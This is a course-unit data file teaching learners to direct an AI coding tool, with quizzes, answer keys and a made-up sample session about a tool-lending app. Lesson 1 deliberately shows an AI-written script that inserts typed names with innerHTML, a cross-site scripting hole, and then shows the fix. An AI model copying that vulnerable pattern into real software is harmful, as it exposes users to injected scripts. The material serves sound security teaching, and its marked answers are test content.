/* Making with Code · Unit 13 · Build it with AI (optional) */
ICA.addUnit({
  id:"t2u13", track:"t2", n:13, optional:true, title:"Build it with AI", icon:"🤖",
  blurb:"Build an app with an AI coding tool, and stay in charge. You write a brief, work in small steps, read each change, test it like a stranger and refuse what isn’t good enough. A complete sample session is included, with real code and hidden mistakes for you to find. You don’t need an AI account. This unit is optional.",
  goals:[
    "Write a one-page brief for an app, with a list of things it must never do",
    "Direct an AI coding tool in small steps, and save each good version",
    "Read a change, and decide whether to keep it, ask about it or refuse it",
    "Test an app like a stranger, and check that nothing old is broken",
    "Notice secrets, hidden requests and projects that need an expert",
    "Say honestly what an AI tool wrote, and what you understand yourself"
  ],
  read:[
    {book:"missing", where:"2026 lectures “Agentic Coding” and “Code Quality”", note:"Written for computer science students, so it moves fast and names many tools. Read it beside the lessons."},
    {book:"mdn", where:"Background reading: MDN’s JavaScript reference", note:"For every name you don’t know in code that a tool wrote."}
  ],
  checkpoint:[
  "t2u13-q02",
  "t2u13-q04",
  "t2u13-q09",
  "t2u13-q11",
  "t2u13-q15",
  "t2u13-q17",
  "t2u13-q22",
  "t2u13-q24",
  "t2u13-q28",
  "t2u13-q34",
  "t2u13-q39",
  "t2u13-q45"
],
  cpBank:[
    {id:"t2u13-cp01", lesson:"t2u13-l1", level:1, q:"Which sentence describes the way of working in this unit?", options:[
        {t:"The tool decides, and you look at how the result feels", why:"That would be close to vibe coding. In this unit, a person makes the decisions and reads the code."},
        {t:"You decide, the tool writes, you read and test", ok:true, why:"You hand over the writing, but you still judge the result yourself."},
        {t:"You write, and the tool decides if the code is good", why:"In this unit, the tool does the writing, and you decide if the code is good."},
        {t:"The tool writes and tests, and you publish the result", why:"If you publish at that point, nobody has checked what the tool did."}
      ]},
    {id:"t2u13-cp02", lesson:"t2u13-l2", level:1, q:"Which line belongs on the never list of a reading diary?", options:[
        {t:"Show the number of pages for each month as a chart", why:"A chart would be an extra feature, and it can wait."},
        {t:"Let people choose between a light and a dark theme", why:"Light or dark is a question of taste. Neither one can harm anybody."},
        {t:"Sort the books by title, author or date", why:"Sorting is a normal feature, so it goes under “What it does”."},
        {t:"Show a person’s notes to anyone else", ok:true, why:"People write their notes for themselves. Showing them to others would break a promise."}
      ]},
    {id:"t2u13-cp03", lesson:"t2u13-l3", level:1, q:"When should you make a commit while you work with an AI tool?", options:[
        {t:"After a step has passed your checks", ok:true, why:"If you only commit after your checks, each commit is a version you can trust."},
        {t:"As soon as the tool says that it has finished", why:"When the tool says that it has finished, you haven’t checked anything yet."},
        {t:"Once a day, with everything from that day", why:"If one commit holds several steps, you can’t undo them one by one."},
        {t:"Only when the whole app is ready to publish", why:"If you wait that long, you have no earlier version to go back to when something breaks."}
      ]},
    {id:"t2u13-cp04", lesson:"t2u13-l4", level:2, q:"You asked for bigger buttons. The message says: “Done. I also simplified the form.” The diff shows that the line `<label for=\"city\">City</label>` was removed. What is the best answer?", options:[
        {t:"Keep all of it, because a shorter form is easier to fill in", why:"Without the label, people who use a screen reader no longer hear what the field is for."},
        {t:"Refuse all of it, and ask for the bigger buttons again", why:"There’s nothing wrong with the buttons. You can refuse just one part of a change."},
        {t:"Keep the buttons, and ask for the label back", ok:true, why:"You keep the part you asked for, and the label that got lost comes back."},
        {t:"Add a new label by hand somewhere above the form", why:"This may work, but it mixes two changes, and there was nothing wrong with the old line."}
      ]},
    {id:"t2u13-cp05", lesson:"t2u13-l5", level:2, q:"A habit tracker counts days in a row. It uses `new Date(\"2026-05-01\")`. Friends in Chile and Canada say that their count is one day behind. Everyone in Korea is happy. What should you ask for?", options:[
        {t:"Dates built from year, month and day, in local time", ok:true, why:"A date written as text like this is read as midnight in UTC. West of UTC, it’s still the day before at that moment."},
        {t:"A setting in which people type their country", why:"The device already knows its time zone, so people don’t need to type anything. The code has to use it."},
        {t:"A message that tells people to correct their clock", why:"Their clocks are right. The app reads the date in the wrong way."},
        {t:"One extra day for everyone in the Americas", why:"An extra day would repair the count for some people and break it for others."}
      ]},
    {id:"t2u13-cp06", lesson:"t2u13-l6", level:2, q:"You search the code of your AI-written poem app for `http`. You find `<link href=\"https://fonts.example/style.css\">`. Your brief says: no outside fonts. What is the problem with it?", options:[
        {t:"The page looks different from what the brief describes", why:"The page may look different, but the brief’s rule about fonts has another reason."},
        {t:"Each visitor’s browser contacts a company you didn’t choose", ok:true, why:"To load the style sheet, each browser contacts that address, so the company there learns about the visit."},
        {t:"The font can read all the poems on the page and change them", why:"A style sheet isn’t a script, so it can’t do that. There’s still a good reason for the rule."},
        {t:"Links that start with `http` don’t work in published apps", why:"Links like this do work in published apps, and that’s why you have to look for them."}
      ]},
    {id:"t2u13-cp07", lesson:"t2u13-l7", level:2, q:"Two fixes for a wrong total have failed. The first one rounded the number. The second one rounded it earlier. What is the most useful next message?", options:[
        {t:"“Round it in a third place, and test it well this time.”", why:"Rounding has already failed twice, and this message asks for the same idea a third time."},
        {t:"“The total is still wrong. You said that it was fixed.”", why:"You’re right to say so, but the message gives the tool no new information."},
        {t:"“Please write the whole app again, without this mistake.”", why:"You’d get a whole new app to check, and you still wouldn’t know the cause."},
        {t:"“List three possible causes and a test for each. Change nothing.”", ok:true, why:"This message drops the idea that failed and starts looking for the cause."}
      ]},
    {id:"t2u13-cp08", lesson:"t2u13-l8", level:2, q:"You can explain your whole app except `sortByDate`. You want to share it with your choir. Which plan fits this unit?", options:[
        {t:"Share it, because one function is only a small part of it", why:"If this function fails one day, you won’t be able to repair it."},
        {t:"Study the function, or write a simpler one, then share it", ok:true, why:"After that, you can explain every line of the app you share."},
        {t:"Remove dates from the app, so that nothing needs sorting", why:"The choir may need the dates, so you’d be taking away something useful."},
        {t:"Share it, and ask the choir to report strange dates", why:"Reports are helpful, but you still couldn’t understand what causes the strange dates."}
      ]},
    {id:"t2u13-cp09", lesson:"t2u13-l4", level:3, q:"Before a step, 18 tests passed. Now 17 pass, and the tool says: “One old test was out of date, so I removed it.” The brief hasn’t changed. What follows?", options:[
        {t:"Nothing. 17 of 17 is as good as 18 of 18", why:"All 17 tests pass, but the app is now checked in one place fewer than before."},
        {t:"The tool found a mistake in your brief", why:"If the brief were wrong, you’d change the brief first. Nobody has decided to do that."},
        {t:"A rule may be broken now, and no test would show it", ok:true, why:"The missing test may have protected a rule. Put it back, run it with the new code and compare with the brief."},
        {t:"The other 17 tests are probably out of date too", why:"One removed test doesn’t tell you anything about the other 17. Look at the one that’s missing."}
      ]},
    {id:"t2u13-cp10", lesson:"t2u13-l6", level:3, q:"Your app for your own running times works well. Your club wants all 80 members to log in and see each other’s times and heart rates. What is the wisest first step?", options:[
        {t:"Ask the tool to add accounts, in small steps with a commit after each", why:"Small steps are a good habit, but you still couldn’t judge whether the accounts are safe."},
        {t:"Offer a page without accounts or health data, and ask an expert about the rest", ok:true, why:"The club gets something useful this way, and nobody’s data is at risk."},
        {t:"Write a longer never list, so that the tool takes more care of the data", why:"A never list guides the tool, but it doesn’t show that the result is safe."},
        {t:"Let ten members try it first, and add the other 70 if nobody complains", why:"If their data is open to others, the ten members won’t notice, so they won’t complain either."}
      ]},
    {id:"t2u13-cp11", lesson:"t2u13-l3", level:3, q:"After Step 6, an old feature is broken. The versions after Steps 1 to 5 are saved, and the feature works in the version of Step 5. What does this tell you, and what do you do?", options:[
        {t:"Step 6 broke it. Compare its diff with Step 5", ok:true, why:"Step 5 still worked, so the mistake must be in the lines that changed between Step 5 and Step 6."},
        {t:"Any step may have broken it. Read the whole app again", why:"The feature worked after Step 5, so you don’t need to search the earlier steps."},
        {t:"The feature was never good. Remove it from the feature list", why:"The feature worked until Step 5, so it was fine. Your feature list helped you find the problem."},
        {t:"The commits are damaged. Start again from an empty folder", why:"The commits work, because you could go back and see that Step 5 was fine. They’re helping you find the problem."}
      ]},
    {id:"t2u13-cp12", lesson:"t2u13-l8", level:3, q:"Someone says: “My AI version took 20 minutes. By hand it was five hours. So AI is 15 times faster.” The 20 minutes are the time until the first screen appeared. Nobody has tested it. What is wrong with the comparison?", options:[
        {t:"Five hours is too long for an app by hand, so the number can’t be right", why:"Five hours may well be right. Look at the other number, the 20 minutes."},
        {t:"It would be better to compare the number of lines, because time depends on the computer", why:"The number of lines doesn’t show how useful an app is, and most of the time here isn’t the computer’s."},
        {t:"AI tools are never faster than people, so there must be a mistake somewhere", why:"AI tools can be faster than people. You’d need a fair comparison to see how much."},
        {t:"One number ends at a finished app, the other at an unchecked first try", ok:true, why:"The five hours end with a finished app. The 20 minutes leave out the reading, testing and repairs."}
      ]}
  ],
  lessons:[
    {
      id:"t2u13-l1", title:"What changes when AI writes the code, and what stays your job", minutes:55,
      hook:{q:"An AI tool builds a small page with a list of tools. You add “Drill”. It works. You add “Ladder”. It works. What do you know now?", options:["The page is ready to use", "The page works for those two names", "The page works for any name", "Nothing at all"], answer:1, reveal:"**It works for those two names.** That is useful, but it is little. In this lesson you get this page, code and all. Then you look for a name that shows what is wrong with it."},
      goals:[
        "Say what an AI coding tool can take over, and what stays with you",
        "Run AI-written code and look for a mistake before anyone points it out",
        "Follow the four checks that this unit uses after every change",
        "Choose the app you will build in this unit"
      ],
      learn:[
        {h:"A new word for not looking", body:[
          {lead:"In February 2025, the computer scientist Andrej Karpathy gave a name to a new habit: vibe coding."},
          "**The sample AI session in this lesson was written for this unit.** It isn’t a record of real people or of a real product. The names in this app are sample data.",
          "You tell an AI tool what you want. It writes the code. You don’t read the code. You look at the result, and ask again if something seems wrong. Karpathy described it as a way to make small weekend projects that nobody depends on.",
          "The word spread fast. In November 2025, the Collins dictionary chose [[app-ai-vibe-coding|vibe coding]] as its Word of the Year.",
          "Other programmers wanted a clear line. One of them, Simon Willison, draws it at checking. Once a person has reviewed and tested the code and could teach it to someone else, the name no longer fits. The tool was then only a typing assistant.",
          {table:[
              ["", "Vibe coding", "Directed work (this unit)"],
              ["You read the code", "No", "Yes, every change"],
              ["You test it", "A quick look", "On purpose, with a list"],
              ["Good for", "A toy for yourself, for one weekend", "An app that other people use"]
            ]},
          "An app that lends things holds other people’s names. So in this unit we read, test and sometimes refuse."
        ]},
        {h:"What changes, and what doesn’t", body:[
          "In Unit 12 you built an app by hand. You decided what it should do, wrote the code, tested it and published it. With an AI tool, one of those jobs changes a lot. The others stay.",
          {fig:"<svg viewBox=\"0 0 340 372\"><defs><marker id=\"t2u13a1\" viewBox=\"0 0 10 10\" refX=\"9\" refY=\"5\" markerWidth=\"5\" markerHeight=\"5\" orient=\"auto\"><path class=\"d-inkf\" d=\"M0 0 L10 5 L0 10z\"/></marker></defs><rect class=\"d-rose\" x=\"40\" y=\"8\" width=\"260\" height=\"46\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"28\" text-anchor=\"middle\">You decide what the app</text><text x=\"170\" y=\"45\" text-anchor=\"middle\">must and must never do</text><rect class=\"d-rose\" x=\"40\" y=\"80\" width=\"260\" height=\"34\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"102\" text-anchor=\"middle\">You ask for one small step</text><rect class=\"d-gold\" x=\"40\" y=\"140\" width=\"260\" height=\"34\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"162\" text-anchor=\"middle\">The tool writes the code</text><rect class=\"d-rose\" x=\"40\" y=\"200\" width=\"260\" height=\"34\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"222\" text-anchor=\"middle\">You read it and test it</text><rect class=\"d-rose\" x=\"40\" y=\"260\" width=\"260\" height=\"34\" rx=\"8\" stroke-width=\"2\"/><text x=\"170\" y=\"282\" text-anchor=\"middle\">You keep it, or send it back</text><path class=\"d-ink\" d=\"M170 54 V78\" stroke-width=\"2\" marker-end=\"url(#t2u13a1)\"/><path class=\"d-ink\" d=\"M170 114 V138\" stroke-width=\"2\" marker-end=\"url(#t2u13a1)\"/><path class=\"d-ink\" d=\"M170 174 V198\" stroke-width=\"2\" marker-end=\"url(#t2u13a1)\"/><path class=\"d-ink\" d=\"M170 234 V258\" stroke-width=\"2\" marker-end=\"url(#t2u13a1)\"/><path class=\"d-ink\" d=\"M40 277 H16 V97 H38\" fill=\"none\" stroke-width=\"2\" marker-end=\"url(#t2u13a1)\"/><text class=\"s\" x=\"170\" y=\"316\" text-anchor=\"middle\">The line on the left: next step, or try again</text><rect class=\"d-rose\" x=\"60\" y=\"338\" width=\"18\" height=\"18\" rx=\"4\" stroke-width=\"2\"/><text x=\"84\" y=\"352\">Person</text><rect class=\"d-gold\" x=\"180\" y=\"338\" width=\"18\" height=\"18\" rx=\"4\" stroke-width=\"2\"/><text x=\"204\" y=\"352\">AI tool</text></svg>", alt:"A vertical flow of five boxes. You decide what the app must and must never do. You ask for one small step. The tool writes the code. You read it and test it. You keep it, or send it back. A line leads from the last box back to the second. Four boxes belong to a person and one to the AI tool.", cap:"Four boxes for you, one for the tool."},
          {table:[
              ["Takes less of your time", "Stays with you"],
              ["Typing the code", "Knowing the people who will use it"],
              ["Remembering exact names and symbols", "Deciding what the app must never do"],
              ["Starting from an empty file", "Seeing that something is wrong"],
              ["Writing a second version of the same thing", "Being responsible for the result"]
            ]},
          "The right column needs what you learned in Units 1 to 12. You can’t judge a page if you can’t read it."
        ]},
        {h:"How this unit works", body:[
          "You will follow one sample session from start to finish. Our example app is the lending list from Unit 12: it shows who has which tool, and when it is due back. This time, an AI coding tool writes a second version of it. You take the part of the person who asks, reads and decides.",
          "The assistant in the session has no name, on purpose. The conversation is made up, but the code is real. Each version was run and tested, and some of them contain a mistake. You get to look first. The explanation comes after.",
          "So you don’t need an AI account. There are two ways through the unit, and you can switch at any time:",
          {table:[
              ["Without an AI tool", "With an AI tool"],
              ["Follow the sample session and find the mistakes", "Do the same, then repeat each step with your own app"],
              ["Practice each skill on your Unit 12 app", "Build a new version of your app, step by step"],
              ["Everything you need is on the page", "Use nothing private, and check the rules of the tool (Unit 11, Lesson 12)"]
            ]},
          "As of December 2026, these tools come as a chat, as suggestions in a code editor, or as an agent that changes your files. Unit 11, Lesson 9 compares them ({{ai-coding-tools}}). The habits here work with all three."
        ]},
        {h:"Your turn 1: try to break it", body:[
          {h:"Your turn 1"},
          "This is the first request of the session, and the answer.",
          {ex:"Here is my brief. Do step 1 only: a page where I can add a tool and see the list, with a message when the list is empty. No lending yet.", label:"You ask (sample session)"},
          {ex:"Done. I created `index.html`, `style.css` and `app.js`. You can add tools, and the list updates right away.", label:"Sample AI answer (written for this unit)"},
          "Here is the page, without the `<head>` part:",
          {code:"<h1>Tool library</h1>\n<p id=\"status\" role=\"status\"></p>\n<main>\n  <section>\n    <h2>Add a tool</h2>\n    <form id=\"add-form\">\n      <label for=\"name\">Tool name</label>\n      <input id=\"name\" type=\"text\" maxlength=\"60\" autocomplete=\"off\" required>\n      <button type=\"submit\">Add tool</button>\n    </form>\n  </section>\n  <section>\n    <h2>All tools</h2>\n    <p id=\"empty\">No tools yet. Add your first one above.</p>\n    <ul id=\"list\"></ul>\n  </section>\n</main>", lang:"html", label:"HTML tab: what the assistant sent", weblab:"wl-scratch"},
          "And here is the script:",
          {code:"// Page code for the tool library.\nconst $ = (selector) => document.querySelector(selector);\nlet tools = [];\n\nfunction announce(text) {\n  $(\"#status\").textContent = text;\n}\n\nfunction render() {\n  $(\"#empty\").hidden = tools.length > 0;\n  $(\"#list\").innerHTML = tools\n    .map((tool) => `<li><h3>${tool.name}</h3><p>On the shelf</p></li>`)\n    .join(\"\");\n}\n\nfunction addTool(event) {\n  event.preventDefault();\n  const name = $(\"#name\").value.trim();\n  tools.push({ name, borrower: \"\", due: \"\" });\n  $(\"#add-form\").reset();\n  announce(`Added ${name}.`);\n  render();\n}\n\n$(\"#add-form\").addEventListener(\"submit\", addTool);\nrender();", lang:"js", label:"JavaScript tab: what the assistant sent", weblab:"wl-scratch"},
          {ol:[
              "Open the Web Lab’s Blank page. Put the first piece in the **HTML** tab and the second in the **JavaScript** tab. If a tab already has code, choose **Replace**.",
              "In the Preview, add **Drill** and **Ladder**.",
              "Now stop being gentle with the page. Try at least three names that a tired or curious person could type. Include one with an HTML tag around a word.",
              "Write down each name and what the page showed."
            ]},
          "Look at the script too. Which line would you ask about?"
        ]},
        {h:"Check Your turn 1", body:[
          "You may have found two problems.",
          "**A name made of spaces.** The list gets a tool with no name. The first request didn’t ask for this check, so it comes later in the session. If you noticed it, good: write it on your list.",
          "**A name with a tag in it.** Type `<b>Saw</b>`. The list shows a bold **Saw**, and the `<b>` is gone. The page reads the name as HTML. This is the line:",
          {code:"  $(\"#list\").innerHTML = tools\n    .map((tool) => `<li><h3>${tool.name}</h3><p>On the shelf</p></li>`)\n    .join(\"\");", lang:"js", label:"The line that causes it"},
          {list:[
              "`$` is a function on line 2 of the script. It is short for `document.querySelector`.",
              "In `addTool`, `{ name, borrower: \"\", due: \"\" }` is short for `{ name: name, borrower: \"\", due: \"\" }`.",
              "`map` makes a new list. Here it turns each tool into a piece of HTML text.",
              "`join(\"\")` puts the pieces together into one text.",
              "`innerHTML` reads that text as HTML, and the typed name is part of it."
            ]},
          "A bold word does no harm. But a name could also contain code, and then the browser could run it. You met this in Unit 4: it is called [[js-xss|cross-site scripting]]. The brief for our example app has a rule against it, and the tool’s answer broke the rule."
        ]},
        {h:"Send it back", body:[
          "“It’s broken” isn’t enough. Say what you typed, what happened and what to do instead.",
          {ex:"I typed `<b>Saw</b>` as a tool name and it became bold. My brief says: never treat what people type as HTML. Please build the list with `createElement` and `textContent`, and use `innerHTML` nowhere.", label:"You ask (sample session)"},
          "The new version makes real elements and puts the name in as text:",
          {code:"function makeCard(tool) {\n  const card = document.createElement(\"li\");\n  const title = document.createElement(\"h3\");\n  title.textContent = tool.name;\n  const status = document.createElement(\"p\");\n  status.textContent = \"On the shelf\";\n  card.append(title, status);\n  return card;\n}\n\nfunction render() {\n  $(\"#empty\").hidden = tools.length > 0;\n  $(\"#list\").replaceChildren(...tools.map(makeCard));\n}", lang:"js", label:"The fixed version"},
          {list:[
              "`createElement` and `append` build one card, as in Unit 12.",
              "`textContent` shows the name exactly as typed.",
              "`replaceChildren(…)` empties the list and puts the new cards in. The three dots hand over the cards one by one."
            ]},
          "Now type `<b>Saw</b>` again in the fixed version. It appears with its tags, letter for letter. **The same test, after the fix:** that is how you know."
        ]},
        {h:"Four checks after every change", body:[
          "Do the same four things after each answer. You will use them in every lesson.",
          {ol:[
              "**Read** the change itself, not only the message about it.",
              "**Try** the new part, with easy and difficult input.",
              "**Go through the feature list**: does everything that worked before still work?",
              "**Save** the version if it is good. If not, ask for a fix first."
            ]},
          {key:"The tool’s message tells you what it says it did. The code and your tests tell you what it did."},
          "The next lessons take these checks one at a time. First comes the part before all of them: a clear brief."
        ]},
        {h:"Your turn 2: choose your app", body:[
          {h:"Your turn 2"},
          "Pick the app you will use in this unit. Any of these is fine:",
          {list:[
              "**The app you built in Unit 12**, as a second version made in a new folder. This is the best choice, because you can compare the two in Lesson 8.",
              "**A new small idea of your own**, for one person and one problem.",
              "**A ready-made idea:** habit tracker, packing list, study timer or recipe box."
            ]},
          "Write one sentence: who is it for, and what does it help them do? Then write one input that could break it."
        ]},
        {h:"Check Your turn 2", body:[
          {ex:"A packing list for my brother, who forgets chargers. It helps him see what isn’t in the bag yet. An input that could break it: an item called `Cable <USB>`.", label:"Example: a model answer"},
          "The sentence names one person and one problem. The input is something a real person could type. An unsafe page would read `<USB>` as a tag, and the list would show only “Cable”.",
          "Your app shouldn’t need accounts, payments or health details. Lesson 6 explains why."
        ]},
        {h:"Where you’ll see this", body:[
          {list:[
              "**At work:** a coworker shows a small tool “made in an hour”. Ask who has read the code, and what happens with a strange name.",
              "**In app stores and online shops:** some small apps are now made this way. You can’t see that from the outside, so be careful with what you type in.",
              "**In your own old code:** the four checks work just as well for code that you or a classmate wrote."
            ]}
        ]},
        {h:"Common mistakes", body:[
          {table:[
              ["Mistake", "Better"],
              ["“It works” after two easy tries", "Try input that a stranger would type"],
              ["Believing the message “Done”", "Read the code and run it"],
              ["Asking the tool “Are you sure?”", "Run a test that can fail"],
              ["Saying “the AI made it” when something breaks", "You kept it, so it is yours to fix"]
            ]}
        ]},
        {h:"Key terms", body:[
          {terms:["app-ai-vibe-coding", "ai-coding-assistant", "js-xss", "code-review"]}
        ]}
      ],
      try:[
        {id:"t2u13-l1-x1", after:1, type:"sort", q:"Who does each job in the way this unit works?", buckets:["The person", "The AI tool can do it"], items:[
            {t:"Decide that borrowers’ names must stay on the device", b:0, why:"This is a promise to real people, so a person has to make it and keep it."},
            {t:"Type a first version of the form", b:1, why:"A form is routine code, and you can check it afterward."},
            {t:"Notice that someone can’t read the small text", b:0, why:"Noticing this takes a person who knows the user or watches them."},
            {t:"Suggest three ways to sort a list", b:1, why:"The tool can make suggestions, and then you choose one."},
            {t:"Decide if a change is good enough to keep", b:0, why:"You’re the one who keeps the code, so you’re responsible for it."},
            {t:"Write the same button again for another page", b:1, why:"The button already exists as a pattern, and a tool is good at repeating patterns."}
          ]},
        {id:"t2u13-l1-x2", after:3, type:"mcq", q:"A page puts each typed name into its list with `innerHTML`, which is unsafe. You add “Drill” and “Ladder”, and both look fine. Why didn’t these names show the problem?", options:[
            {t:"The mistake only appears after the page is reloaded", why:"Reloading the page has nothing to do with this mistake."},
            {t:"They were typed before the list was ready", why:"Both names appeared at once, so the list was ready."},
            {t:"They contain no characters that mean something in HTML", ok:true, why:"The signs `<` and `>` mark tags in HTML. A name without them looks the same either way."},
            {t:"They are too short for `innerHTML` to change them", why:"The length makes no difference. `<b>a</b>` is short, and it does show the problem."}
          ]},
        {id:"t2u13-l1-x3", after:4, type:"spot", q:"This is part of another AI-written script for a guest list. Tap the parts that treat typed text as HTML.", ask:"is unsafe", mono:true, parts:[
            {t:"const name = box.value.trim();", flag:false, why:"This line only reads the box and removes extra spaces, so it’s safe."},
            "\n",
            {t:"row.innerHTML = `<td>${name}</td>`;", flag:true, why:"This line puts the typed name into the page as HTML, so tags in the name would work as tags."},
            "\n",
            {t:"count.textContent = guests.length;", flag:false, why:"The number of guests is only a number, and `textContent` shows it as text."},
            "\n",
            {t:"title.innerHTML = \"Guest: \" + name;", flag:true, why:"You can’t see a tag in this line, but the name that somebody types may contain one."},
            "\n",
            {t:"note.textContent = name;", flag:false, why:"`textContent` shows the characters just as they were typed."}
          ]},
        {id:"t2u13-l1-x4", after:6, type:"order", q:"Put the four checks in order.", items:[
            {t:"Read the change itself", why:"Start by reading the change, so you know what to test."},
            {t:"Try the new part with easy and difficult input", why:"You’ve read the change, so now you can test what it does."},
            {t:"Go through the whole feature list", why:"A change can also break an older feature, so check the whole list."},
            {t:"Save the version, or ask for a fix", why:"Decide at the end, when you’ve seen how all the checks went."}
          ]},
        {id:"t2u13-l1-x5", after:5, type:"match", q:"Match each piece of JavaScript to what it does.", pairs:[
            ["`createElement(\"li\")`", "Makes a new list item", "`createElement` makes the item, but it isn’t on the page yet."],
            ["`textContent`", "Puts characters in exactly as typed", "If the text contains tags, people see them as characters, and they do nothing."],
            ["`append`", "Puts elements inside another one", "For example, `append` can put a name and a status into a card."],
            ["`replaceChildren`", "Swaps the old contents for new ones", "`replaceChildren` empties the list and fills it again in one step."]
          ]},
        {id:"t2u13-l1-x6", after:5, type:"mcq", q:"Which request for a fix gives the tool the most to work with?", options:[
            {t:"“The list is still wrong. Please look at all the code again and repair everything you can find.”", why:"This message doesn’t say what you typed or what you saw. The tool may also change things that were fine."},
            {t:"“I typed `A & B <new>` and the list showed only `A & B`. Show names exactly as typed.”", ok:true, why:"The tool learns what you typed, what the list showed and what you want instead."},
            {t:"“My brief was very clear about safety, and I expected a much better first version than this one.”", why:"Your complaint may be fair, but it doesn’t say what went wrong."},
            {t:"“Are you certain that this page is safe for every person who will ever use it?”", why:"You’d only get a promise from the tool, because the question doesn’t describe a problem."}
          ]},
        {id:"t2u13-l1-x7", after:6, type:"explain", q:"A friend says: “If the AI writes the code, I don’t need to learn to code.” Use Round 1 of the session to answer.", size:"3–5 sentences", model:"In Round 1 the page looked finished, and the message said “Done”. Two easy names worked. But `innerHTML` stood next to a typed name, and that is a risk. Without that knowledge, you would keep an unsafe page. So you may type less code, but you still need to read it.", points:[
            "Says that the page looked fine at first",
            "Names the problem with typed text and `innerHTML`",
            "Explains that knowing code helped to find it",
            "Says that reading and judging stay with the person"
          ]}
      ],
      apply:{intro:"Choose your app and get your workplace ready.", tasks:[
          {t:"Start your project", how:[
              "Choose your app and your way through the unit: with or without an AI tool.",
              "Make a new, empty folder. Don’t work in the folder of your Unit 12 app. On a phone, make a new repository on GitHub’s website instead.",
              "If you use an AI tool, read its rules on price and on what happens to your text (Unit 11, Lesson 12). Check that you are allowed to use it.",
              "Write three difficult inputs for your app. You will need them in Lesson 5."
            ], write:"My app is for… It helps them… Three difficult inputs: 1… 2… 3…"}
        ], proof:"One sentence about your app, a new empty folder or repository, and three inputs that could break the app."},
      read:[
        {book:"missing", where:"“Agentic Coding”", note:"Written for computer science students. Read the opening for a picture of what coding agents do."}
      ],
      sources:[
        {t:"Andrej Karpathy, post on X (February 2025) that introduced “vibe coding”, as reported with the Collins announcement by Euronews (November 6, 2025)", url:"https://euronews.com/culture/2025/11/06/vibe-coding-named-word-of-the-year-by-collins-dictionary"},
        {t:"Simon Willison (March 19, 2025), “Not all AI-assisted programming is vibe coding (but vibe coding rocks)”, the author’s own site", url:"https://simonwillison.net/2025/Mar/19/vibe-coding/"},
        {t:"MIT, The Missing Semester (2026), “Agentic Coding”", url:"https://missing.csail.mit.edu/2026/agentic-coding"}
      ]
    },
    {
      id:"t2u13-l2", title:"Write the brief: what it does, for whom, and what it must never do", minutes:60,
      hook:{q:"You ask an AI tool: “Make me an app for lending tools.” You say nothing about where the list is saved. What will probably happen?", options:[
          "The tool leaves saving out and tells you",
          "The tool always asks you first",
          "The tool chooses something, and may not mention it",
          "The app can’t be made"
        ], answer:2, reveal:"**It chooses something, and may not mention it.** Some tools do ask, but don’t count on it. A gap in your request is filled with something likely, not with what you wanted. A brief closes the gaps that matter to you."},
      goals:[
        "Write a one-page brief with six parts",
        "Turn a vague wish into a line that you can test",
        "Write a “must never do” list that protects the people who use your app",
        "Use the brief afterward to check the result"
      ],
      learn:[
        {h:"Seven words, many guesses", body:[
          {lead:"“Make me an app for lending tools.” It is seven words, and it leaves almost every decision open."},
          "**The brief in this lesson belongs to a sample AI session that was written for this unit.** It isn’t a record of real people or of a real product. The names in this app are sample data.",
          "A tool that gets this request still returns an app. So something must fill the gaps. Here are some of the questions that the sentence doesn’t answer:",
          {list:[
              "Is it for one person, or does everyone need an account?",
              "Where is the list saved: on the phone, or on a company’s computer?",
              "Is a tool overdue on its due date, or the day after?",
              "Does it have to work with no signal?",
              "May it load fonts or scripts from other sites?"
            ]},
          "For a toy, any answer is fine. For the people in a lending list, two of these answers decide who can see their names.",
          "A [[app-ai-brief-term|brief for an AI tool]] is one page that answers the questions you care about. You write it once, before any code. Then you give it to the tool at the start, and you use it yourself in every check."
        ]},
        {h:"Six parts", body:[
          "Unit 11, Lesson 9 covers the parts of one good request: context, rules, an example, small steps. A brief does the same for a whole project. The one for our example app has six parts, and an example at the end.",
          {table:[
              ["Part", "It answers"],
              ["1. Who it is for", "Which person, which problem, which device?"],
              ["2. What it does", "What are the few features, with their exact rules?"],
              ["3. How it is built", "Which languages, files, names and shapes of data?"],
              ["4. What it must never do", "What would harm someone or break a promise?"],
              ["5. For everyone who uses it", "What do keyboards, small screens and mistakes need?"],
              ["6. How we work", "How big are the steps, and what must be reported?"]
            ]},
          "You know parts 1 and 2 from Unit 12: one person, one problem, the smallest version that helps. They don’t change because a tool writes the code."
        ]},
        {h:"Who, and what", body:[
          "This is the start of the brief for our example app. It describes the person who will use the app, without a name.",
          {ex:"Who it is for\nOne person who looks after a shelf of tools that eight neighbors share. The app is used on one phone. It must answer: who has the ladder, and when is it due back?\n\nWhat it does\n1. Add a tool by name.\n2. Lend a tool: choose the tool, type the borrower’s name, choose the day it is due back.\n3. Return a tool.\n4. Show every tool: on the shelf, or who has it and when it is due. Overdue tools come first. A tool is overdue from the day **after** its due date.\n5. Search by tool or borrower.\n6. Save the list in this browser. Download a backup file, and open one again.\n7. Work offline after the first visit, and be ready to add to a home screen.", label:"Example: the brief, parts 1 and 2", mono:true},
          "Look at number 4. “Overdue” sounds clear, but it isn’t. Is a tool late on its due date? The brief gives an exact rule: from the day **after**. It takes one sentence, and it will settle an argument in Lesson 4.",
          "The list also has an end. If a feature isn’t there, you didn’t ask for it. That makes extra things easy to notice."
        ]},
        {h:"What it must never do", body:[
          "This part is the shortest, and it protects people.",
          {ex:"What it must never do\n- Never send anything to another address. No accounts, no tracking, no outside fonts or scripts.\n- Never treat what people type as HTML.\n- Never delete or replace the list without asking.", label:"Example: the brief, part 4", mono:true},
          {table:[
              ["The rule", "Whom it protects"],
              ["Nothing goes to another address", "The borrowers: their names stay on one phone"],
              ["Typed text is never HTML", "Everyone who opens the list (Lesson 1)"],
              ["No deleting without asking", "The person with the phone, on a bad day when a cold thumb taps the wrong thing"]
            ]},
          "Call it the [[app-ai-never-list|never list]]. It differs from a “not now” list. Photos of the tools are “not now”: a fine idea for later. Sending names to a stranger is “never”.",
          "To write yours, finish this sentence three times: “I would be ashamed if the app…”"
        ]},
        {h:"How it is built, and how we work", body:[
          "Part 3 keeps the code simple enough for you to read.",
